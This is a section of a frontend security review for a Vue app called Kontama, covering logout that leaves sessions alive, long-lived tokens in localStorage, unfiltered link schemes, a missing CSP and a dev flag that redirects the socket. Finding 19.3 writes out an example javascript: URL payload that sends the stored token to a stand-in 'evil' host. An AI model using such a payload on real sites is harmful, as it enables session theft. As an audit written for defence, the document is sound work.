# 19 — Frontend (Vue)

**Files reviewed:** `frontend/src/mixins/socket.ts`, `frontend/src/router.ts`,
`frontend/src/sso-handoff.ts`, `frontend/src/components/stack/StackHeader.vue`,
`StackServices.vue`, `frontend/src/pages/ImageDetail.vue`, `frontend/src/components/images/images.ts`,
`frontend/src/components/signatures/signatures.ts`, `frontend/src/components/templates/TemplateDialog.vue`,
`frontend/src/components/git/*`, `frontend/src/components/Terminal.vue`, plus a sweep of all
`:href` bindings and raw-HTML sinks.

Done well: there is **no `v-html`, `innerHTML`, `insertAdjacentHTML` or `document.write`**
anywhere, so server data (logs, compose files, image labels, scan findings, catalog texts) is
always rendered as text. Links built from image labels and provenance are filtered to `http(s)`
(`ociInfo`, `safeUrl`). Template "source" links come from validated `https` URLs or fail earlier.
xterm's link addon is disabled. Hiding pages by role is only cosmetic, but the server enforces
every role check (area 2), which is the right place.

---

## 19.1 "Log out" doesn't end the session, and non-admins get a "permission denied" — Medium (bug)

**Status: ✅ Fixed.** New public `logout` handler: revokes the session, disconnects the socket and every other tab using the same session (`sessionEnded`), and writes a `logout` audit entry instead of `permission_denied`. The UI reloads to the sign-in page. e2e: `review.js`.

`logout()` emits `"logout"` and then deletes the token locally:

```ts
logout() {
    socket.emit("logout", () => { });
    this.storage().removeItem("token");
```

The backend has **no `logout` handler** (no `socket.on("logout")` anywhere). Consequences:
- **The socket stays authenticated.** `socket.userID`/`userRole` stay set on the server. On a
  shared or kiosk computer, the next person can open the dev tools in the "logged out" tab and
  emit any event (`getStack`, `terminalInput`, `deployStack`) as the previous user, until the tab
  is closed.
- **The token stays valid forever.** Tokens have no expiry (1.1) and nothing revokes them, so a
  copy taken earlier (XSS, extension, backup of the browser profile) keeps working after logout.
- **Non-admins are "denied".** `logout` isn't in `permissions.ts`, so it counts as admin-only.
  Every viewer/editor logout writes `Denied logout for user …` to the server log and a
  `permission_denied` entry to the audit log, which is false alarm noise in the security trail
  (see 2.7).

**Fix:** add a public `logout` handler that clears `userID`/`userRole`, leaves all rooms and
terminals, and (ideally) revokes the token. A per-user token version, bumped on logout and
password change, also fixes 1.14. Add `logout` to `PUBLIC_EVENTS`.

## 19.2 The never-expiring token is kept in `localStorage` by default — Medium (design)

**Status: 🟡 Partly fixed.** The token in `localStorage` now expires (30 days by default, adjustable down to 7) and is revoked on logout. An HttpOnly cookie was not done.

`remember` defaults to **on** (`localStorage.remember !== "0"`), so the JWT goes into
`localStorage`. It has no expiry and survives browser restarts. Anything that can run script on
the origin (an XSS, a malicious or compromised browser extension, a shared profile) can read it
and keep a permanent session, including an admin one, which is root on every host (5.2, 7.x).
The SSO handoff puts the token in a URL fragment first (3.5), which adds history/referrer
exposure.

**Fix:** give tokens a lifetime (e.g. 7–30 days with sliding renewal) and server-side
revocation (19.1). Consider an `HttpOnly; Secure; SameSite=Strict` cookie for the socket.io
handshake instead of a token readable by JavaScript. Default "remember me" to off for admin
accounts.

## 19.3 `x-dockge.urls` links are not limited to http(s) — Low

`StackHeader.vue` turns every entry of `x-dockge.urls` from the compose file into
`<a :href="item.url">`, without checking the scheme. Vue 3 does not sanitize `href`, so a stack
can carry `javascript:fetch('//evil/?t='+localStorage.token)`. The compose file comes from
editors, linked **Git repositories** (anyone with push access, not necessarily a Kontama user)
and templates.

Today the links have `target="_blank" rel="noopener"`, and modern browsers don't run a
`javascript:` URL in a new noopener tab (the new tab has an opaque origin). So this is not
exploitable as-is. But it is one refactor away from stored XSS (dropping `target`, or someone
copying the pattern into a same-tab link). The other link sources were already filtered for
this exact reason.

**Fix:** filter with the existing `safeUrl()` (`/^https?:\/\//`) and show non-http entries as
plain text.

## 19.4 No Content-Security-Policy as a safety net — Low

**Status: ✅ Fixed.** The server sends a Content-Security-Policy with every response: scripts only from Kontama itself (no inline scripts, no eval), inline styles allowed (CodeMirror, xterm.js and Font Awesome add them at run time), images from Kontama, `data:` and `https:` (template logos), the socket only to the same origin, `object-src 'none'`, `base-uri`/`form-action 'self'`. Framing is forbidden (`frame-ancestors 'none'` and `X-Frame-Options: DENY`); `KONTAMA_FRAME_ANCESTORS` allows dashboards. Also `X-Content-Type-Options: nosniff` and `Referrer-Policy: same-origin`. Browsers report blocks to `/api/csp-report`, logged once each; the UI test run fails on any. The logo in the sidebar and setup page was an `<object>` and is an `<img>` now.

The server sends no CSP (1.9). With the `v-html`-free codebase the risk is low, but a CSP like
`default-src 'self'; img-src 'self' https: data:; connect-src 'self' wss:; frame-ancestors 'none'`
would limit any future XSS (no exfiltration to other hosts), stop clickjacking, and make the
remote template logos (9.7) an explicit choice. Vite's build output works with `script-src 'self'`.

## 19.5 A localStorage flag redirects the socket (and the token) to port 5001 — Info

```ts
if (env === "development" || localStorage.dev === "dev") {
    url = location.protocol + "//" + location.hostname + ":5001";
```

With `localStorage.dev = "dev"` the app connects to port 5001 on the same hostname and sends the
stored token there (`loginByToken`). Setting the flag needs script access or a shared browser
already. But behind a reverse proxy, port 5001 on that hostname may be a *different* service, or
another user's on shared hosting. A development switch shouldn't be reachable in production
builds. Gate it on `import.meta.env.DEV` only.
